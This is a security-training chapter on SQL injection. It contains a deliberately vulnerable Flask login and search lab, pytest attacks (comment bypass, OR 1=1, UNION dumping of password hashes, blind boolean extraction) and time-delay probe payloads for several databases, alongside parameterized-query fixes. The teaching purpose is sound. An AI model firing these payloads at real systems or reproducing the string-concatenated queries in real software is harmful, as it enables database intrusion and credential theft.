# Chapter 6: SQL injection


SQL injection happens when user input is pasted into the text of a database query, so the input can change what the query does. It is one of the oldest web flaws and still one of the most damaging, because a single injectable parameter can expose or change an entire database. The fix is simple and complete: parameterized queries.

## 6.1 How the flaw arises

Consider this line, which builds a login query by joining strings:

```python
# not run: fragment
query = "SELECT * FROM users WHERE username = '" + username + "' AND password_hash = '" + h + "'"
```

With `username = alice` the query is what the developer intended. With `username = admin'--` it becomes:

```sql
SELECT * FROM users WHERE username = 'admin'--' AND password_hash = '...'
```

The quote closes the string early, and `--` starts a comment that removes the password check. The database does exactly what it is told. The flaw is not in the database; it is in letting data become code.

## 6.2 Finding injection points

Any input that might reach a query is a candidate: form fields, URL parameters, JSON values, cookies, and headers that applications log or look up, such as `User-Agent` or `X-Forwarded-For`. Classic probes, sent one at a time in Repeater while watching for differences:

1. **A single quote** `'`. A `500` error or a database error message suggests the quote broke the query's syntax.
2. **Two quotes** `''`. If one quote breaks the page and two fix it, you are almost certainly inside a SQL string.
3. **Boolean pairs.** Append `' AND '1'='1` and then `' AND '1'='2`. If the first returns the normal page and the second returns an empty or different one, your condition is being evaluated.
4. **Time delays.** If nothing visible changes, ask the database to wait: `'||pg_sleep(5)--` on PostgreSQL (or `'; SELECT pg_sleep(5)--` where stacked queries work), `' AND SLEEP(5)-- ` on MySQL, `'; WAITFOR DELAY '0:0:5'--` on Microsoft SQL Server. A five-second delay that appears and disappears with your payload is proof.

Comment syntax differs by database. MySQL needs a space or control character after `--`, so testers write `-- ` or use `#`; SQLite, PostgreSQL and SQL Server accept `--` alone. PortSwigger's SQL injection cheat sheet lists these differences for the major databases ([SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)).

## 6.3 Kinds of SQL injection

- **In-band, error-based.** The application shows database errors, which leak the query and sometimes data.
- **In-band, UNION-based.** You append `UNION SELECT` to pull rows from other tables into the page's normal output.
- **Blind, boolean-based.** The page shows no data, but it behaves differently when your condition is true, so you extract data one yes-or-no question at a time.
- **Blind, time-based.** No visible difference at all; you infer answers from response times.
- **Out-of-band.** The database is made to contact a server you control, for example by DNS. Burp Collaborator (Professional) exists partly for this.
- **Second-order.** Input is stored safely, then later pasted into a query by a different feature, such as a username used in an admin report. You inject in one place and it fires in another.

## 6.4 Lab: exploit and fix a vulnerable login and search

The Chapter 6 lab has a login endpoint and a product search, each with a vulnerable and a fixed implementation. Read the vulnerable branches first: both build SQL by concatenation, and the login handler also returns database errors to the user, including the query.

```python
"""Chapter 6 lab: SQL injection in a login form and a product search."""
import hashlib
import sqlite3

from flask import Flask, g, jsonify, request


def _hash(password: str) -> str:
    # Lab only: a fast unsalted hash keeps the example short. Chapter 10 explains why
    # real systems use a slow, salted password hash such as Argon2id or bcrypt.
    return hashlib.sha256(password.encode()).hexdigest()


def _seed(db: sqlite3.Connection) -> None:
    db.executescript(
        """
        CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT UNIQUE,
                            password_hash TEXT, role TEXT);
        CREATE TABLE products (id INTEGER PRIMARY KEY, name TEXT, category TEXT,
                               price REAL, released INTEGER);
        """
    )
    db.executemany(
        "INSERT INTO users (username, password_hash, role) VALUES (?, ?, ?)",
        [("admin", _hash("S3cret-admin-pass!"), "admin"),
         ("alice", _hash("alice-pass-2026"), "user")],
    )
    db.executemany(
        "INSERT INTO products (name, category, price, released) VALUES (?, ?, ?, ?)",
        [("Lockpick practice set", "Gifts", 24.0, 1),
         ("Cipher wheel", "Gifts", 9.5, 1),
         ("Unreleased gadget", "Gifts", 99.0, 0),
         ("Burp mug", "Kitchen", 12.0, 1)],
    )
    db.commit()


def create_app(secure: bool = False) -> Flask:
    app = Flask(__name__)
    db = sqlite3.connect(":memory:", check_same_thread=False)
    _seed(db)

    @app.post("/login")
    def login():
        username = request.form.get("username", "")
        password = request.form.get("password", "")
        if secure:
            # FIX: a parameterized query. The driver sends the SQL text and the
            # values separately, so the values can never change the query's structure.
            row = db.execute(
                "SELECT username, role FROM users WHERE username = ? AND password_hash = ?",
                (username, _hash(password)),
            ).fetchone()
        else:
            # VULNERABLE: user input is pasted into the SQL text.
            query = ("SELECT username, role FROM users WHERE username = '" + username +
                     "' AND password_hash = '" + _hash(password) + "'")
            try:
                row = db.execute(query).fetchone()
            except sqlite3.Error as exc:
                # VULNERABLE too: database errors are shown to the user.
                return jsonify(error=str(exc), query=query), 500
        if row is None:
            return jsonify(ok=False), 401
        return jsonify(ok=True, user=row[0], role=row[1])

    @app.get("/products")
    def products():
        category = request.args.get("category", "Gifts")
        if secure:
            rows = db.execute(
                "SELECT name, price FROM products WHERE category = ? AND released = 1",
                (category,),
            ).fetchall()
        else:
            query = ("SELECT name, price FROM products WHERE category = '" + category +
                     "' AND released = 1")
            try:
                rows = db.execute(query).fetchall()
            except sqlite3.Error:
                return jsonify(error="database error"), 500
        return jsonify(products=[{"name": n, "price": p} for n, p in rows])

    return app
```

The tests perform five attacks. Read each one, run it, then try the same payloads by hand in Repeater against `python run_lab.py sqli`.

```python
from labs.sqli import create_app


def login(client, username, password="anything"):
    return client.post("/login", data={"username": username, "password": password})


def test_normal_login_works_in_both_versions():
    for secure in (False, True):
        client = create_app(secure).test_client()
        assert login(client, "alice", "alice-pass-2026").get_json()["ok"] is True
        assert login(client, "alice", "wrong").status_code == 401


def test_comment_bypass_logs_in_as_admin_without_password():
    vulnerable = create_app(secure=False).test_client()
    resp = login(vulnerable, "admin'--")
    assert resp.get_json() == {"ok": True, "role": "admin", "user": "admin"}

    fixed = create_app(secure=True).test_client()
    assert login(fixed, "admin'--").status_code == 401


def test_error_message_leaks_query_structure():
    vulnerable = create_app(secure=False).test_client()
    resp = login(vulnerable, "'")
    assert resp.status_code == 500
    assert "SELECT username, role FROM users" in resp.get_json()["query"]


def test_or_true_reveals_unreleased_products():
    vulnerable = create_app(secure=False).test_client()
    names = [p["name"] for p in
             vulnerable.get("/products", query_string={"category": "Gifts' OR 1=1--"}).get_json()["products"]]
    assert "Unreleased gadget" in names

    fixed = create_app(secure=True).test_client()
    assert fixed.get("/products", query_string={"category": "Gifts' OR 1=1--"}).get_json()["products"] == []


def test_union_attack_reads_the_users_table():
    vulnerable = create_app(secure=False).test_client()
    # Step 1: find the number of columns with ORDER BY.
    assert vulnerable.get("/products", query_string={"category": "Gifts' ORDER BY 2--"}).status_code == 200
    assert vulnerable.get("/products", query_string={"category": "Gifts' ORDER BY 3--"}).status_code == 500
    # Step 2: UNION SELECT two columns from another table.
    payload = "x' UNION SELECT username, password_hash FROM users--"
    rows = vulnerable.get("/products", query_string={"category": payload}).get_json()["products"]
    assert {r["name"] for r in rows} == {"admin", "alice"}
    assert all(len(r["price"]) == 64 for r in rows)  # the SHA-256 hashes

    fixed = create_app(secure=True).test_client()
    assert fixed.get("/products", query_string={"category": payload}).get_json()["products"] == []


def boolean_oracle(client, condition):
    """True if the injected condition holds: the page then lists Gifts products."""
    payload = f"Gifts' AND ({condition})--"
    return bool(client.get("/products", query_string={"category": payload}).get_json()["products"])


def extract_admin_role(client):
    """Blind boolean extraction of one short value, one character at a time."""
    value = ""
    for position in range(1, 10):
        for ch in "abcdefghijklmnopqrstuvwxyz":
            cond = (f"SELECT substr(role,{position},1) FROM users "
                    f"WHERE username='admin'")
            if boolean_oracle(client, f"({cond})='{ch}'"):
                value += ch
                break
        else:
            return value
    return value


def test_blind_boolean_extraction():
    vulnerable = create_app(secure=False).test_client()
    assert boolean_oracle(vulnerable, "1=1") is True
    assert boolean_oracle(vulnerable, "1=2") is False
    assert extract_admin_role(vulnerable) == "admin"

    fixed = create_app(secure=True).test_client()
    assert boolean_oracle(fixed, "1=1") is False
```

Walking through them:

1. **Login bypass.** `admin'--` comments out the password check, so the database returns the admin row.
2. **Error leakage.** A lone `'` produces a syntax error, and the vulnerable handler echoes the query, handing you its structure.
3. **Hidden data.** The search adds `AND released = 1`. The payload `Gifts' OR 1=1--` makes the condition always true and comments out the rest, revealing the unreleased product. This mirrors the PortSwigger Apprentice lab "SQL injection vulnerability in WHERE clause allowing retrieval of hidden data".
4. **UNION extraction.** `ORDER BY 2` succeeds and `ORDER BY 3` fails, so the query returns two columns. `x' UNION SELECT username, password_hash FROM users--` then puts usernames and password hashes where product names and prices belong. In a real database you would first find table and column names from the schema catalogue (`information_schema.tables` and `information_schema.columns` on MySQL, PostgreSQL and SQL Server; `sqlite_master` on SQLite).
5. **Blind boolean extraction.** `boolean_oracle` asks a yes-or-no question by appending `AND (condition)`: products appear only when it is true. `extract_admin_role` then recovers a value one character at a time. This is slow by hand and is exactly what automation does at scale.

In every test the fixed version returns nothing unusual. The parameterized query sends the SQL text and the values separately, so `admin'--` is simply a username that does not exist.

## 6.5 Practice targets

- **Juice Shop:** the "Login Admin" challenge is solvable with a payload in the email field of the login form; later challenges ask you to log in as specific users and to extract the whole user table through the product search API. Watch the error messages Juice Shop returns: they tell you the database is SQLite.
- **DVWA:** the SQL Injection page at Low takes a numeric user ID inside quotes. Try `1' OR '1'='1`, then a UNION that lists users and password hashes. The SQL Injection (Blind) page shows only "exists" or "missing", so use boolean questions. Read the Impossible level's source to see the fix in PHP: a prepared statement with a bound parameter.
- **Web Security Academy:** the SQL injection topic runs from the login-bypass lab "SQL injection vulnerability allowing login bypass" through UNION attacks, examining the database, blind injection with conditional responses, errors and time delays, to out-of-band techniques ([SQL injection labs](https://portswigger.net/web-security/sql-injection)).

## 6.6 About automated tools

sqlmap automates detection and extraction for most databases ([sqlmap](https://sqlmap.org/)). It is excellent for learning what is possible on your lab and on DVWA. On real targets, be careful: its higher `--level` and `--risk` settings send many requests and some payloads can modify data, and many bug bounty programs ban automated exploitation. Once you have confirmed injection by hand, the proof a program needs is usually one harmless query, such as the database version, not a dump.

## 6.7 The fix: parameterized queries everywhere

Use parameterized queries (also called prepared statements with bound parameters) for every query that includes a value from outside the code. The pattern exists in every mainstream language:

```python
# not run: fragment
# Python: sqlite3 uses ? placeholders, psycopg uses %s; never string formatting
cur.execute("SELECT id FROM users WHERE email = %s", (email,))
```

```javascript
// not run: fragment
// Node.js with node-postgres
const { rows } = await pool.query("SELECT id FROM users WHERE email = $1", [email]);
```

```java
// not run: fragment
// Java JDBC
PreparedStatement ps = conn.prepareStatement("SELECT id FROM users WHERE email = ?");
ps.setString(1, email);
```

```php
// not run: fragment
// PHP PDO
$stmt = $pdo->prepare('SELECT id FROM users WHERE email = ?');
$stmt->execute([$email]);
```

The lab above shows the full, working Python version.

Four points trip up teams that think they have already fixed this:

1. **ORMs are safe only when used as designed.** Django, SQLAlchemy, Hibernate and Sequelize parameterize their normal query builders, but every one of them has a raw-SQL escape hatch, and string formatting inside it reintroduces the flaw.
2. **Identifiers cannot be parameters.** Table names, column names and `ORDER BY` directions cannot be bound. If users choose a sort column, map their choice through an allowlist: `{"price": "price", "name": "name"}[choice]`.
3. **Escaping is not a substitute.** Hand-written escaping misses edge cases such as character-set tricks and numeric contexts without quotes. Parameterization removes the problem instead of chasing it.
4. **Defence in depth still helps.** Connect with a database account that has only the privileges the application needs, never return database errors to users, and log query errors so you notice probing. A web application firewall may block common payloads, but it is a speed bump, not a fix.

The OWASP SQL Injection Prevention Cheat Sheet covers each of these in detail ([OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)).

## 6.8 Exercises

1. In the lab, write a UNION payload for `/products` that returns the SQLite version (`sqlite_version()`) as a product name. Why must your SELECT return exactly two columns?
2. Modify `extract_admin_role` to extract the first eight characters of the admin's password hash instead. How many requests does it need in the worst case, and how could you reduce that?
3. The search page lets users sort by a column passed as `?sort=price`. Write a safe implementation in Python.
4. A developer says, "We use an ORM, so we can't have SQL injection." Write two sentences in reply.
5. In DVWA at Medium, the SQL injection input is a dropdown and the value is not quoted. Explain why `mysql_real_escape_string`-style escaping does not help in a numeric context, then exploit it through Burp.
